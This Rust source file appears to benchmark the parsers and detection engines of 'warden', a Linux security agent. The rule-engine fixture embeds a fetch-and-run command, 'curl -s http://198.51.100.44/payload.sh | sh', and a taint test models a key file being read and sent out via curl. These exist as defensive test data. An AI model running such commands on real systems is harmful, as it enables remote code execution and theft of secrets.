use std::time::Instant;
use warden::binary_provenance::parse_elf_build_id;
use warden::cloud_sync::parse_rfc3339_unix;
use warden::detect::{FindingType, ProcessInfo};
use warden::dpi_meta::{parse_dns_message, parse_tls_client_hello};
use warden::events::RawEvent;
use warden::fleet_context::parse_container_context;
use warden::hmac::{hmac_sha256, sha256};
use warden::ioc_engine::IocEngine;
use warden::rule_engine::CustomRuleEngine;
use warden::taint::{TaintSource, TaintTracker};

fn bench<F: FnMut()>(name: &str, iters: u64, mut f: F) {
    for _ in 0..(iters / 20).max(100) {
        f();
    }
    let start = Instant::now();
    for _ in 0..iters {
        f();
        std::hint::black_box(());
    }
    let elapsed = start.elapsed();
    let ns_per_op = elapsed.as_nanos() as f64 / iters as f64;
    let ops_per_sec = iters as f64 / elapsed.as_secs_f64();
    println!(
        "BENCH|{}|{}|{:.1}|{:.0}",
        name, iters, ns_per_op, ops_per_sec
    );
}

fn main() {
    let raw_evt = vec![0u8; 128];
    bench("RawEvent::decode (128B)", 5_000_000, || {
        let _ = std::hint::black_box(RawEvent::decode(&raw_evt));
    });

    let cgroup = "0::/kubepods.slice/kubepods-burstable.slice/kubepods-burstable-pod12345678_1234_1234_1234_123456789abc.slice/cri-containerd-abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789.scope";
    bench("K8s Cgroup Parser", 1_000_000, || {
        let _ = std::hint::black_box(parse_container_context(cgroup));
    });

    let rule_eng = CustomRuleEngine::with_builtin_pack();
    let proc_info = ProcessInfo {
        pid: 4242,
        ppid: 1,
        uid: 0,
        comm: "curl".to_string(),
        exe: Some("/usr/bin/curl".to_string()),
        cmdline: Some("curl -s http://198.51.100.44/payload.sh | sh".to_string()),
        cgroup: Some(cgroup.to_string()),
        starttime: Some(1000),
    };
    bench("CustomRuleEngine (builtin)", 200_000, || {
        let _ = std::hint::black_box(rule_eng.evaluate(
            FindingType::ProcessCreation,
            &proc_info,
            Some(443),
        ));
    });

    let mut ioc = IocEngine::new();
    let mut feed = String::new();
    for i in 0..500 {
        feed.push_str(&format!("198.51.{}.{}\n", i / 255, i % 255));
        feed.push_str(&format!("evil-c2-{}.example.org\n", i));
    }
    let _ = ioc.load_feed_lines("bench", &feed);
    bench("IocEngine IP Match (1k)", 1_000_000, || {
        let _ = std::hint::black_box(ioc.match_ip("198.51.1.44"));
    });
    bench("IocEngine Domain Match", 500_000, || {
        let _ = std::hint::black_box(ioc.match_domain("sub.evil-c2-250.example.org"));
    });

    let mut taint = TaintTracker::new();
    let mut pid_seq = 10_000u32;
    bench("TaintTracker (4-step)", 200_000, || {
        pid_seq = pid_seq.wrapping_add(2);
        taint.mark_tainted(
            pid_seq,
            "python3",
            TaintSource::SensitiveInodeAccess,
            "tls.key".into(),
            1_000_000,
        );
        taint.on_fork(pid_seq, pid_seq + 1, 1_000_100);
        taint.on_connect(pid_seq + 1, 0, "curl", "198.51.100.44:443", 1_000_200);
        taint.on_exit(pid_seq, None);
        taint.on_exit(pid_seq + 1, None);
        let _ = taint.drain();
    });

    let tls_hello: Vec<u8> = vec![
        0x16, 0x03, 0x01, 0x00, 0x3b, 0x01, 0x00, 0x00, 0x37, 0x03, 0x03, 0, 1, 2, 3, 4, 5, 6, 7,
        8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 27, 28, 29, 30,
        31, 0x00, 0x00, 0x02, 0x13, 0x01, 0x01, 0x00, 0x00, 0x0e, 0x00, 0x00, 0x00, 0x0a, 0x00,
        0x08, 0x00, 0x00, 0x05, b'a', b'.', b'c', b'o', b'm',
    ];
    bench("TLS ClientHello DPI", 1_000_000, || {
        let _ = std::hint::black_box(parse_tls_client_hello(&tls_hello));
    });

    let dns_pkt: Vec<u8> = vec![
        0x12, 0x34, 0x01, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x03, b'a', b'p',
        b'i', 0x0b, b'w', b'a', b'r', b'd', b'e', b'n', b'c', b'l', b'o', b'u', b'd', 0x03, b'o',
        b'r', b'g', 0x00, 0x00, 0x01, 0x00, 0x01,
    ];
    bench("DNS Wire Parser", 1_000_000, || {
        let _ = std::hint::black_box(parse_dns_message(&dns_pkt));
    });

    let key = [0x42u8; 32];
    let payload = [0x55u8; 256];
    bench("HMAC-SHA256 (256B)", 500_000, || {
        let _ = std::hint::black_box(hmac_sha256(&key, &payload));
    });

    bench("SHA-256 (256B)", 1_000_000, || {
        let _ = std::hint::black_box(sha256(&payload));
    });

    bench("RFC3339 Timestamp Parse", 2_000_000, || {
        let _ = std::hint::black_box(parse_rfc3339_unix("2026-12-05T14:40:00Z"));
    });

    let elf_hdr = std::fs::read("target/release/warden").unwrap_or_default();
    let elf_slice = &elf_hdr[..elf_hdr.len().min(65536)];
    bench("ELF Build-ID Parse", 200_000, || {
        let _ = std::hint::black_box(parse_elf_build_id(elf_slice));
    });
}
